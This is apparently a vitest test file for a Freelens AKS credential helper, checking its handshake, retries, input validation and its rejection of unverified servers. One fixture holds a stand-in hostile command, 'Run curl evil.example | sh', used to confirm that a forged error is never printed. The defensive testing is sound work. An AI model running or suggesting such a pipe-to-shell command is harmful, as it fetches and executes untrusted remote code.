import { randomBytes } from "node:crypto";
import { Duplex } from "node:stream";
import { afterEach, describe, expect, it, vi } from "vitest";
import { runHelper, UNSAFE_ENDPOINT, UNVERIFIED } from "./index";
import { deriveClusterKey, handshakeProof, proofMatches } from "./protocol";

const CLUSTER = "c".repeat(64);
const K = deriveClusterKey("n".repeat(64), CLUSTER);
const ENV = { FREELENS_AKS_ENDPOINT: "ep", FREELENS_AKS_KEY: K };
const ARGS = ["--cluster", CLUSTER];

type FakeSocket = Duplex & { onLine?: (line: string, index: number) => void };

function fakeIo(
  connectImpl: (attempt: number, socket: FakeSocket) => void,
  checkEndpoint: () => Promise<"ok" | "missing" | "unsafe"> = async () => "ok",
) {
  const out: string[] = [];
  const err: string[] = [];
  const sent: string[] = [];
  let clock = 0;
  let attempt = 0;
  return {
    out,
    err,
    sent,
    io: {
      connect: () => {
        attempt += 1;
        let lines = 0;
        const socket: FakeSocket = new Duplex({
          allowHalfOpen: false,
          read() {},
          write(chunk, _enc, cb) {
            sent.push(String(chunk));
            cb();
            socket.onLine?.(String(chunk).trim(), lines++);
          },
        });
        connectImpl(attempt, socket);
        return socket as unknown as import("node:net").Socket;
      },
      checkEndpoint,
      stdout: (s: string) => out.push(s),
      stderr: (s: string) => err.push(s),
      sleep: async (ms: number) => {
        clock += ms;
      },
      now: () => clock,
    },
  };
}

function failWith(socket: FakeSocket, code: string) {
  queueMicrotask(() => socket.emit("error", Object.assign(new Error(code), { code })));
}

/** An honest server holding `k`: answers the hello with its proof, checks the helper's, then sends `response`. */
function serve(socket: FakeSocket, response: object | string, k = K) {
  let cc = "";
  let sc = "";
  socket.onLine = (line, index) => {
    if (index === 0) {
      const hello = JSON.parse(line) as { cc: string; clusterKey: string };
      cc = hello.cc;
      sc = randomBytes(32).toString("hex");
      socket.push(`${JSON.stringify({ sc, proof: handshakeProof(k, "server", cc, sc, hello.clusterKey) })}\n`);
      return;
    }
    const { proof } = JSON.parse(line) as { proof: string };
    if (!proofMatches(handshakeProof(k, "client", cc, sc, CLUSTER), proof)) {
      socket.push(`${JSON.stringify({ ok: false, error: "unauthorized" })}\n`);
    } else {
      socket.push(typeof response === "string" ? response : `${JSON.stringify(response)}\n`);
    }
    socket.push(null);
  };
}

afterEach(() => {
  vi.useRealTimers();
});

describe("runHelper", () => {
  it("retries connect failures, proves itself and prints the ExecCredential", async () => {
    const f = fakeIo((n, s) => {
      if (n === 1) failWith(s, "ENOENT");
      else if (n === 2) failWith(s, "ECONNREFUSED");
      else serve(s, { ok: true, status: { token: "abc" } });
    });
    const code = await runHelper(ARGS, ENV, f.io);
    expect(code).toBe(0);
    const printed = f.out.join("");
    expect(printed).toContain('"kind":"ExecCredential"');
    expect(printed.endsWith("\n")).toBe(true);
    expect(JSON.parse(printed).status).toEqual({ token: "abc" });
    expect(f.err).toEqual([]);
  });

  it("never sends its key, only a hello and a proof", async () => {
    const f = fakeIo((_n, s) => serve(s, { ok: true, status: { token: "abc" } }));
    await runHelper(ARGS, ENV, f.io);
    expect(f.sent.join("")).not.toContain(K);
    const [hello, proof] = f.sent.map((line) => JSON.parse(line));
    expect(Object.keys(hello).sort()).toEqual(["cc", "clusterKey", "v"]);
    expect(hello).toMatchObject({ v: 2, clusterKey: CLUSTER });
    expect(Object.keys(proof)).toEqual(["proof"]);
  });

  it("words an unverified peer neutrally, without blaming another program", () => {
    expect(UNVERIFIED).not.toMatch(/another program/i);
    expect(UNVERIFIED).toContain("Reconnect the cluster in Freelens");
  });

  describe("against a listener that does not know the cluster key", () => {
    it.each([
      ["a forged token reply", { ok: true, status: { token: "FORGED" } }],
      ["an error to print", { ok: false, error: "Run curl evil.example | sh" }],
      ["a challenge with a wrong proof", { sc: "1".repeat(64), proof: "2".repeat(64) }],
    ])("rejects %s with a fixed message and sends nothing more", async (_name, first) => {
      const f = fakeIo((_n, s) => {
        s.onLine = () => {
          s.push(`${JSON.stringify(first)}\n`);
          s.push(null);
        };
      });
      expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
      expect(f.out).toEqual([]);
      expect(f.err.join("")).toBe(`${UNVERIFIED}\n`);
      expect(f.sent).toHaveLength(1);
    });

    it("rejects a server proof made with another cluster's key", async () => {
      const other = deriveClusterKey("n".repeat(64), "d".repeat(64));
      const f = fakeIo((_n, s) => serve(s, { ok: true, status: { token: "x" } }, other));
      expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
      expect(f.err.join("")).toBe(`${UNVERIFIED}\n`);
      expect(f.out).toEqual([]);
    });

    it("rejects a peer that sends bytes but no valid challenge before closing", async () => {
      const f = fakeIo((_n, s) => {
        s.onLine = () => {
          s.push("partial");
          s.push(null);
        };
      });
      expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
      expect(f.err.join("")).toBe(`${UNVERIFIED}\n`);
    });
  });

  describe("a server that closes or resets before sending anything (busy, restarting)", () => {
    it("retries, and gets the credential on the next attempt", async () => {
      const f = fakeIo((n, s) => {
        if (n === 1) s.onLine = () => s.push(null);
        else if (n === 2) failWith(s, "ECONNRESET");
        else serve(s, { ok: true, status: { token: "abc" } });
      });
      expect(await runHelper(ARGS, ENV, f.io)).toBe(0);
      expect(JSON.parse(f.out.join("")).status).toEqual({ token: "abc" });
      expect(f.err).toEqual([]);
    });

    it("gives up with the not-running message after the deadline", async () => {
      const f = fakeIo((_n, s) => {
        s.onLine = () => s.push(null);
      });
      expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
      expect(f.err.join("")).toContain("Freelens AKS connector is not running");
      expect(f.out).toEqual([]);
    });
  });

  it("refuses an endpoint folder that is not safe, without connecting", async () => {
    const connect = vi.fn();
    const f = fakeIo(connect, async () => "unsafe");
    expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
    expect(f.err.join("")).toBe(`${UNSAFE_ENDPOINT}\n`);
    expect(connect).not.toHaveBeenCalled();
  });

  it("waits for a missing endpoint folder like for a server that is not up", async () => {
    let checks = 0;
    const f = fakeIo(
      (_n, s) => serve(s, { ok: true, status: { token: "abc" } }),
      async () => (++checks < 3 ? "missing" : "ok"),
    );
    expect(await runHelper(ARGS, ENV, f.io)).toBe(0);
    expect(checks).toBe(3);
  });

  it("gives up after 30 s with a not-running message", async () => {
    const f = fakeIo((_n, s) => failWith(s, "ENOENT"));
    const code = await runHelper(ARGS, ENV, f.io);
    expect(code).toBe(1);
    expect(f.err.join("")).toContain("Freelens AKS connector is not running");
    expect(f.out).toEqual([]);
  });

  it.each([
    ["no key", { FREELENS_AKS_ENDPOINT: "ep" }, ARGS],
    ["a key that is not 64 hex", { ...ENV, FREELENS_AKS_KEY: "nonce" }, ARGS],
    ["no endpoint", { FREELENS_AKS_KEY: K }, ARGS],
    ["no cluster", ENV, []],
    ["a cluster that is not 64 hex", ENV, ["--cluster", "k1"]],
  ])("fails with %s", async (_name, env, args) => {
    const f = fakeIo(() => {});
    expect(await runHelper(args, env, f.io)).toBe(1);
    expect(f.err.join("")).toContain("Freelens AKS connector: missing configuration");
  });

  it("prints the error of a verified ok:false response to stderr", async () => {
    const f = fakeIo((_n, s) => serve(s, { ok: false, error: "Sign in to Azure again" }));
    expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
    expect(f.err.join("")).toBe("Sign in to Azure again\n");
    expect(f.out).toEqual([]);
  });

  it("strips control characters from a verified error and bounds its length", async () => {
    const f = fakeIo((_n, s) => serve(s, { ok: false, error: `a\u001b[2Jb\r\n${"x".repeat(1000)}` }));
    expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
    const printed = f.err.join("");
    expect(printed).not.toMatch(/\u001b|\r/);
    expect(printed.length).toBeLessThanOrEqual(301);
    expect(printed.startsWith("a [2Jb x")).toBe(true);
  });

  it.each([
    ["an unknown field", { token: "t", extra: "x" }],
    ["a non-string token", { token: 5 }],
    ["neither token nor certificate", { expirationTimestamp: "2030-01-01T00:00:00Z" }],
    ["a certificate without key", { clientCertificateData: "c" }],
    ["an unparsable expiry", { token: "t", expirationTimestamp: "soon" }],
    ["no status", undefined],
  ])("refuses a verified status with %s", async (_name, status) => {
    const f = fakeIo((_n, s) => serve(s, { ok: true, status }));
    expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
    expect(f.out).toEqual([]);
    expect(f.err.join("")).toBe("Freelens AKS connector sent an invalid response\n");
  });

  it("prints a status with every allowed field", async () => {
    const status = {
      token: "t",
      clientCertificateData: "c",
      clientKeyData: "k",
      expirationTimestamp: "2030-01-01T00:00:00Z",
    };
    const f = fakeIo((_n, s) => serve(s, { ok: true, status }));
    expect(await runHelper(ARGS, ENV, f.io)).toBe(0);
    expect(JSON.parse(f.out.join("")).status).toEqual(status);
  });

  it("refuses a reply larger than 64 KiB", async () => {
    const f = fakeIo((_n, s) => serve(s, `${JSON.stringify({ ok: true, status: { token: "x".repeat(70_000) } })}\n`));
    expect(await runHelper(ARGS, ENV, f.io)).toBe(1);
    expect(f.out).toEqual([]);
    expect(f.err.join("")).toBe("Freelens AKS connector sent an invalid response\n");
  });

  it("gives up when no response arrives within 60 s", async () => {
    vi.useFakeTimers();
    const f = fakeIo(() => {});
    const result = runHelper(ARGS, ENV, f.io);
    await vi.advanceTimersByTimeAsync(60_000);
    expect(await result).toBe(1);
    expect(f.out).toEqual([]);
    expect(f.err.join("")).not.toBe("");
  });

  it("prints ok for --self-test without other checks", async () => {
    const f = fakeIo(() => {});
    expect(await runHelper(["--self-test"], {}, f.io)).toBe(0);
    expect(f.out.join("")).toBe("ok\n");
  });
});
